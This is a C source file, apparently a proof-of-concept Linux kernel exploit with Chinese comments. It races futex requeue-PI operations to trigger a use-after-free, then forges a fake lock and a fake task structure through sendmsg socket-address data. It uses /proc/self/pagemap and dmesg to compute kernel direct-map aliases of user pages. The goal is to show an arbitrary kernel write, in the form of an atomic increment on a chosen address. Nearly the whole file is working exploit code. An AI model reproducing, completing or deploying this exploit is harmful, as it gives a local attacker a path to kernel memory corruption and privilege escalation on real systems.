/* uaf12_test.c — 安全证明任意写：内核在 user page2 的线性别名 +0x40 处 atomic_inc，
   我们在用户态读回该页验证。page2 的 pi_blocked_on=0 使链 walk 干净退出。 */
#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <stdint.h>
#include <pthread.h>
#include <fcntl.h>
#include <stdlib.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/socket.h>
#include <sys/un.h>
#include <sys/uio.h>
#include <linux/futex.h>
#include <time.h>

static volatile uint32_t *f_target,*f_wait,*f_chain,*f_hold;
static volatile int waiter_ready, owner_started, waiter_waiting, forge_now, fired;
static int sv[2];
static void *fake_lock, *fake_task;
static uint64_t alias_lock, alias_task;

static long fop(volatile uint32_t *u,int op,uint32_t val,void*to,void*u2,uint32_t v3){
  return syscall(SYS_futex,u,op,val,to,u2,v3);
}
static uint64_t pagemap_pfn(void *p){
  int fd=open("/proc/self/pagemap",O_RDONLY); if(fd<0) return 0;
  uint64_t e=0; off_t off=((uintptr_t)p/4096)*8;
  if(pread(fd,&e,8,off)!=8){ close(fd); return 0; }
  close(fd);
  if(!(e & (1ULL<<63))) return 0;
  return e & ((1ULL<<55)-1);
}
static uint64_t g_linear_base=0;
static uint64_t read_linear_base(void){
  FILE *f=popen("dmesg | grep -a '    memory  :' | head -1","r");
  if(!f) return 0;
  char line[256]; uint64_t v=0;
  if(fgets(line,sizeof line,f)){
    char *p=strstr(line,"0x");
    if(p) v=strtoull(p,NULL,16);
  }
  pclose(f);
  return v;
}
static uint64_t alias_of(void *p){
  uint64_t pfn=pagemap_pfn(p); if(!pfn) return 0;
  if(!g_linear_base) g_linear_base=read_linear_base();
  if(!g_linear_base) return 0;
  return g_linear_base + ((pfn<<12) - 0x40000000ULL);
}

static void *waiter_thread(void *x){
  (void)x;
  fop(f_chain,FUTEX_LOCK_PI,0,NULL,NULL,0);
  waiter_ready=1;
  while(!owner_started) usleep(1000);
  struct timespec ts; clock_gettime(CLOCK_MONOTONIC,&ts); ts.tv_sec+=1;
  waiter_waiting=1;
  long w=fop(f_wait,FUTEX_WAIT_REQUEUE_PI,0,&ts,(void*)f_target,0);
  printf("W: wait ret=%ld errno=%d\n",w,errno);
  long lh=fop(f_hold,FUTEX_LOCK_PI,0,NULL,NULL,0);
  printf("W: holds f_hold ret=%ld\n",lh);
  while(!forge_now){ for(volatile int i=0;i<20000;i++); }
  struct sockaddr_un sa; memset(&sa,0,sizeof sa); sa.sun_family=AF_UNIX;
  unsigned char *raw=(unsigned char*)&sa;
  *(uint64_t*)(raw+0x08)=0UL;
  *(uint64_t*)(raw+0x10)=alias_lock;
  struct iovec iov; char b[8]="x"; iov.iov_base=b; iov.iov_len=1;
  struct msghdr m; memset(&m,0,sizeof m);
  m.msg_name=&sa; m.msg_namelen=sizeof sa; m.msg_iov=&iov; m.msg_iovlen=1;
  sendmsg(sv[0],&m,MSG_DONTWAIT);
  fired=1;
  for(;;){ for(volatile int i=0;i<20000;i++); if(fired>1) break; }
  return NULL;
}
static void *owner_thread(void *x){
  (void)x;
  fop(f_target,FUTEX_LOCK_PI,0,NULL,NULL,0);
  while(!waiter_ready) usleep(1000);
  owner_started=1;
  long lch=fop(f_chain,FUTEX_LOCK_PI,0,NULL,NULL,0);
  printf("O: chain ret=%ld\n",lch);
  return NULL;
}
static void *contender(void *x){
  (void)x;
  printf("C: trigger chain walk...\n"); fflush(stdout);
  long l=fop(f_hold,FUTEX_LOCK_PI,0,NULL,NULL,0);
  printf("C: ret=%ld errno=%d\n",l,errno);
  return NULL;
}

int main(void){
  if(socketpair(AF_UNIX,SOCK_DGRAM,0,sv)) return 1;
  fake_lock=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_PRIVATE|MAP_ANONYMOUS,-1,0);
  fake_task=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_PRIVATE|MAP_ANONYMOUS,-1,0);
  *(volatile uint32_t*)((char*)fake_task+0x40)=0x41414141;  /* counter */
  *(volatile uint64_t*)((char*)fake_task+0x864)=0;          /* pi_lock (unlocked) */
  *(volatile uint64_t*)((char*)fake_task+0x888)=0;          /* pi_blocked_on = NULL → 链干净结束 */
  *(volatile uint64_t*)((char*)fake_lock+0x18)=0ULL;        /* touch page 先 */
  *(volatile uint64_t*)((char*)fake_lock+0x00)=0ULL;
  alias_task=alias_of(fake_task);
  alias_lock=alias_of(fake_lock);
  *(uint64_t*)((char*)fake_lock+0x18)=alias_task | 1ULL;    /* owner = fake task */
  printf("linear_base=0x%lx\n",(unsigned long)g_linear_base);
  printf("fake_lock=%p alias=0x%lx\n", fake_lock,(unsigned long)alias_lock);
  printf("fake_task=%p alias=0x%lx\n", fake_task,(unsigned long)alias_task);
  printf("before: counter@+0x40 = 0x%08x\n", (unsigned)*(volatile uint32_t*)((char*)fake_task+0x40));
  fflush(stdout);
  if(!alias_lock||!alias_task){ printf("alias failed\n"); return 1; }
  f_target=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_wait  =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_chain =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_hold  =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  *f_target=0;*f_wait=0;*f_chain=0;*f_hold=0;
  pthread_t tw,to,tc;
  pthread_create(&tw,NULL,waiter_thread,NULL);
  pthread_create(&to,NULL,owner_thread,NULL);
  while(!waiter_waiting||!owner_started) usleep(1000);
  usleep(100000);
  long r=fop(f_wait,FUTEX_CMP_REQUEUE_PI,1,(void*)1,(void*)f_target,0);
  printf("REQUEUE ret=%ld errno=%d\n",r,errno); fflush(stdout);
  sleep(2);
  forge_now=1;
  for(volatile int i=0;i<500000;i++);
  while(!fired){ for(volatile int i=0;i<10000;i++); }
  pthread_create(&tc,NULL,contender,NULL);
  sleep(2);
  printf("AFTER : counter@+0x40 = 0x%08x\n", (unsigned)*(volatile uint32_t*)((char*)fake_task+0x40));
  fflush(stdout);
  printf("done\n");
  return 0;
}
